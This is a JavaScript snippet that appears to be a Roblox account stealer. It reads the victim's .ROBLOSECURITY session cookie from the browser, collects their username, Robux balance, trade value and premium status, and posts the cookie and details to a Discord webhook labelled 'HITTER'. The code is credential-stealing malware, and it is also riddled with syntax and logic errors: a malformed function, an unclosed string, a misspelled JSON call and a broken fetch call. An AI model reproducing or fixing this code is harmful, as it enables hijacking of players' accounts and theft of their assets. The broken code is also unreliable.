const data = ('https://users.roblox.com/v1/users/authenticated')
const id = data.id
const username = data.name
const displayName = data.displayName;
const webhook = ""
const name  = 'ROBLOSECURITY'

GetCookie(name){
const cookie_data = document.cookie
 const cookie_value =  cookie_data.split(";")
 const parts = cookie_value.split(`; ${name}=`);
  if (parts.length === 2) return parts.pop().split(';').shift();
}
var token = getCookie(".ROBLOSECURITY")

const headshot = `https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${id}&size=420x420&format=Png&isCircular=true

const data2 = `https://economy.roblox.com/v1/user/currency?userId=${id}`
const robux = data2.robux
const crap = `https://www.rolimons.com/playerapi/player/${id}`
const rap  = crap.rap
const premium = crap.premium
const terminated = crap.terminated
const last_location = crap.last_location
const embed = {
  title: "User Logged",
  description: `:cookie:${token}`,
  color: 0x3498db,  // Blue color
  fields: [
    { name: ":shiny_user:Username", value: `${username}`, inline: true },
    { name: ":rap:Rap:", value: `${rap}`, inline: true },
    { name: "premium", value: `${premium}`, inline: true },
    { name: "terminated", value: `${terminated}`, inline: true },
    { name: "Robux", value: `${robux}`, inline: true }
  ],
  footer: {
    text: ":shiny_user:Username:",
    icon_url: `${headshot}`
  },
  timestamp: new Date().toISOString()
};



const payload = {
  username: "HITTER",  // <-- Set the bot's username here
  avatar_url: "https://cdn.discordapp.com/avatars/1431782949392744649/e33048e542675dda066a1dda245bb0eb.webp?size=56",  // Optional: custom avatar image
  content: "",
  embeds: [embed]
};

fetch(webhook, 
  method:'POST'
  headers:{
    content-Type:'application/json' 
      }
body:JSON STRINGIFY(payload)
